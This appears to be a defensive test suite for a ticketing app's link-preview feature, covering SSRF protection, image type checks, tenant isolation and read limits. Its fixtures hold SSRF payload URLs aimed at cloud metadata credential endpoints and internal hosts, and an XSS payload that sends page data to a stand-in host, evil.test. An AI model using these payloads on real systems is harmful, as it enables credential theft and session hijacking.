import { test } from "node:test";
import assert from "node:assert/strict";
import { withServer, html, page, file, redirect, hugePage, previewsOf, isRaster, SECRET, PNG } from "./helpers.mjs";

// Posts the links (three per comment) and checks that nothing inside the VPC was requested and nothing from it shows up.
async function expectNoInternal(s, links, label) {
  for (let i = 0; i < links.length; i += 3) {
    const r = await s.comment(`Links: ${links.slice(i, i + 3).join(" ")}`);
    assert.ok(r.status < 500, `${label}: posting failed with ${r.status} ${r.text.slice(0, 200)}`);
    assert.ok(!r.text.includes(SECRET), `${label}: a preview shows the internal page (${links.slice(i, i + 3).join(" ")})`);
  }
  const l = await s.comments(1);
  assert.ok(!l.text.includes(SECRET), `${label}: the comment list shows an internal page`);
  assert.deepEqual(s.net.touchedInternal(), [], `${label}: internal addresses were requested`);
}

test("S01_ipv4_internal_forms", () => withServer({}, (s) => expectNoInternal(s, [
  "http://169.254.169.254/latest/meta-data/iam/security-credentials/", "http://127.0.0.1:9901/", "http://10.20.4.10/",
  "http://127.1:9901/", "http://2130706433:9901/", "http://0x7f.0.0.1:9901/",
  "http://0/", "http://localhost:9901/", "http://192.168.1.1/",
  "http://100.100.100.200/latest/meta-data/", "http://172.16.0.5/", "http://0177.0.0.1:9901/",
], "IPv4 literals")));

test("S02_ipv6_embedded_forms", () => withServer({}, (s) => expectNoInternal(s, [
  "http://[::1]:9901/", "http://[::ffff:127.0.0.1]:9901/", "http://[::ffff:169.254.169.254]/latest/meta-data/",
  "http://[0:0:0:0:0:ffff:a9fe:a9fe]/latest/meta-data/", "http://[::127.0.0.1]:9901/", "http://[64:ff9b::169.254.169.254]/latest/meta-data/",
  "http://[64:ff9b::a14:40a]/", "http://[fd00:20::4]/", "http://[fe80::1]/",
  "http://[::]:9901/", "http://[::ffff:10.20.4.10]/", "http://[64:ff9b::7f00:1]:9901/",
], "IPv6 literals")));

test("S03_dns_answers_internal", () => withServer({}, (s) => expectNoInternal(s, [
  "http://intranet.example.org/admin", "https://mixed.example.org/", "https://v6.example.org/",
  "https://mapped.example.org/latest/meta-data/", "https://nat64.example.org/", "http://zero.example.org:9901/",
  "http://redis.internal:6379/", "http://LOCALHOST:9901/", "http://intranet.example.org./admin",
], "hostnames resolving inside")));

test("S04_redirect_hops_checked", () => withServer({
  "example.com/r1": redirect("http://169.254.169.254/latest/meta-data/"),
  "example.com/r2": redirect("http://intranet.example.org/admin", 301),
  "example.com/r3": redirect("http://[::ffff:a9fe:a9fe]/latest/meta-data/", 307),
  "example.com/r4": redirect("https://www.example.com/r5"),
  "www.example.com/r5": redirect("http://[64:ff9b::a9fe:a9fe]/latest/meta-data/", 308),
  "example.com/r6": redirect("//127.0.0.1:9901/"),
  "example.com/r7": redirect("https://nat64.example.org/"),
}, (s) => expectNoInternal(s, [
  "https://example.com/r1", "https://example.com/r2", "https://example.com/r3",
  "https://example.com/r4", "https://example.com/r6", "https://example.com/r7",
], "redirects")));

const SVG = Buffer.from('<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.cookie)"><script>alert(1)</script></svg>');
const HTML = Buffer.from("<!doctype html><html><body><script>fetch('/me').then(r=>r.text()).then(t=>location='https://evil.test/?'+t)</script></body></html>");

test("S05_image_type_from_content", () => withServer({
  "example.com/p1": page(html({ ogTitle: "P1", image: "https://img.example.net/evil.png" })),
  "img.example.net/evil.png": file(SVG, "image/png"),
  "example.com/p2": page(html({ ogTitle: "P2", image: "https://img.example.net/evil.jpg" })),
  "img.example.net/evil.jpg": file(HTML, "image/jpeg"),
  "example.com/p3": page(html({ ogTitle: "P3", image: "https://img.example.net/evil.gif" })),
  "img.example.net/evil.gif": file(Buffer.concat([Buffer.from("<html><!-- "), PNG, Buffer.from(" --><script>alert(1)</script></html>")]), "image/gif"),
  "example.com/p4": page(html({ ogTitle: "P4", image: "https://img.example.net/real.webp" })),
  "img.example.net/real.webp": file(SVG, "image/webp"),
}, async (s) => {
  for (const links of ["https://example.com/p1 https://example.com/p2 https://example.com/p3", "https://example.com/p4"]) {
    const r = await s.comment(links);
    assert.equal(r.status, 201, r.text);
    for (const p of previewsOf(r)) {
      if (!p.image_url) continue;
      const img = await s.imageAt(p.image_url);
      if (img.status !== 200) continue;
      const type = img.headers.get("content-type") || "";
      assert.ok(isRaster(img.buf), `${p.title}: kept and served a file that is not an image as ${type}: ${img.buf.subarray(0, 40).toString()}`);
      assert.ok(!/html|svg|xml|javascript/i.test(type), `${p.title}: served as ${type}`);
    }
  }
}));

test("S06_image_fetch_checked_too", () => withServer({
  "example.com/i1": page(html({ ogTitle: "I1", image: "http://169.254.169.254/latest/meta-data/x.png" })),
  "example.com/i2": page(html({ ogTitle: "I2", image: "http://[::ffff:a9fe:a9fe]/x.png" })),
  "example.com/i3": page(html({ ogTitle: "I3", image: "https://nat64.example.org/x.png" })),
  "example.com/i4": page(html({ ogTitle: "I4", image: "https://img.example.net/hop.png" })),
  "img.example.net/hop.png": redirect("http://10.20.4.7/x.png"),
  "example.com/i5": page(html({ ogTitle: "I5", image: "http://[64:ff9b::a14:407]/x.png" })),
  "example.com/i6": page(html({ ogTitle: "I6", image: "http://127.0.0.1:9901/x.png" })),
}, async (s) => {
  for (const links of ["https://example.com/i1 https://example.com/i2 https://example.com/i3", "https://example.com/i4 https://example.com/i5 https://example.com/i6"]) {
    const r = await s.comment(links);
    assert.equal(r.status, 201, r.text);
    for (const p of previewsOf(r)) {
      if (!p.image_url) continue;
      const img = await s.imageAt(p.image_url);
      assert.ok(!img.buf.includes(SECRET), `${p.title}: kept an image from inside the network`);
    }
  }
  assert.deepEqual(s.net.touchedInternal(), [], "og:image URLs inside the network were requested");
}));

test("S07_internal_note_previews_hidden", () => withServer({
  "example.com/runbook": page(html({ ogTitle: "Escalation runbook", image: "https://img.example.net/rb.png" })),
  "img.example.net/rb.png": file(PNG, "image/png"),
}, async (s) => {
  const r = await s.comment("Internal: follow https://example.com/runbook", { internal: true });
  assert.equal(r.status, 201, r.text);
  for (const p of previewsOf(r)) {
    const viaId = await s.image(p.id, { as: "vera" });
    assert.ok([403, 404].includes(viaId.status), `a viewer loaded the image of an internal note's preview: ${viaId.status}`);
    if (p.image_url) {
      const viaUrl = await s.imageAt(p.image_url, { as: "vera" });
      assert.ok([403, 404].includes(viaUrl.status), `a viewer loaded ${p.image_url}: ${viaUrl.status}`);
    }
  }
  const l = await s.comments(1, { as: "vera" });
  assert.ok(!l.text.includes("Escalation runbook"), "a viewer sees an internal note's preview");
}));

test("S08_preview_image_tenant_scoped", () => withServer({
  "example.com/a": page(html({ ogTitle: "Acme only", image: "https://img.example.net/a.png" })),
  "img.example.net/a.png": file(PNG, "image/png"),
}, async (s) => {
  const r = await s.comment("https://example.com/a", { ticket: 2 });
  const p = previewsOf(r)[0];
  assert.ok(p?.image_url, `precondition: Acme's preview has an image (${r.text.slice(0, 200)})`);
  for (const who of ["gina", "gus", "max"]) {
    const g = await s.image(p.id, { as: who, org: 2 });
    assert.ok([403, 404].includes(g.status), `${who} loaded Acme's preview image through Globex: ${g.status}`);
    assert.ok(!g.buf.equals(PNG), `${who} got Acme's image`);
  }
  const viaPath = await s.req("GET", p.image_url.replace(/^\/orgs\/1\//, "/orgs/2/"), { as: "max" });
  assert.ok([403, 404].includes(viaPath.status), `max loaded it through /orgs/2: ${viaPath.status}`);
}));

test("S09_deleted_ticket_preview_gone", () => withServer({
  "example.com/a": page(html({ ogTitle: "On a ticket that gets deleted", image: "https://img.example.net/a.png" })),
  "img.example.net/a.png": file(PNG, "image/png"),
}, async (s) => {
  const r = await s.comment("https://example.com/a", { ticket: 2 });
  const p = previewsOf(r)[0];
  assert.ok(p?.image_url, `precondition: the preview has an image (${r.text.slice(0, 200)})`);
  assert.equal((await s.imageAt(p.image_url)).status, 200, "precondition: the image loads before the ticket is deleted");
  assert.equal((await s.req("DELETE", "/orgs/1/tickets/2", { as: "ada" })).status, 204);
  for (const who of ["aaron", "ada"]) {
    const g = await s.imageAt(p.image_url, { as: who });
    assert.ok([403, 404, 410].includes(g.status), `the image of a deleted ticket's preview still loads for ${who}: ${g.status}`);
  }
}));

test("S10_page_read_bounded", () => withServer({
  "big.example.org/huge": hugePage(200 * 1024 * 1024),
}, async (s) => {
  const r = await s.comment("look https://big.example.org/huge");
  assert.ok(r.status === 201, `${r.status} ${r.text.slice(0, 200)}`);
  assert.ok(s.net.stats.pulledBytes < 16 * 1024 * 1024, `read ${Math.round(s.net.stats.pulledBytes / 1048576)} MB of a page to build a preview`);
}));
